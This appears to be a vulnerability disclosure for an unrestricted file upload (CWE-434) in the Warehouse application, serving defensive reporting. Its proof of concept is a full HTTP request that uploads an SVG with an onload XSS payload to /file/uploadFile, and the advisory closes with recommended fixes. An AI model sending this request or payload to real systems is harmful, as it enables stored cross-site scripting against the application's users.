# Warehouse — Unrestricted Upload (WH-VULN-007)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT |
| Type | Unrestricted Upload |
| CWE | CWE-434 |
| Auth | Any logged-in user |

## Summary

`POST /file/uploadFile` keeps the original extension. No type whitelist or magic-byte check. Multipart max ~1MB.

## PoC

```http
POST /file/uploadFile HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryWHpoc7
Cookie: JSESSIONID=VALID_SESSION
Connection: close

------WebKitFormBoundaryWHpoc7
Content-Disposition: form-data; name="mf"; filename="poc.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>
------WebKitFormBoundaryWHpoc7--


```

Expected: JSON with a stored `path` ending in `.svg` / `_temp`.

## Impact

Hostile content (SVG/HTML) on disk; XSS or worse if later served as executable content.

## Fix

Whitelist extensions; verify magic bytes; neutral stored names.

## References

- `POC_VERIFICATION_REPORT.md` §7

## Evidence (auto-captured)

![WH-VULN-007-uploadFile.png](./screenshots/WH-VULN-007-uploadFile.png)
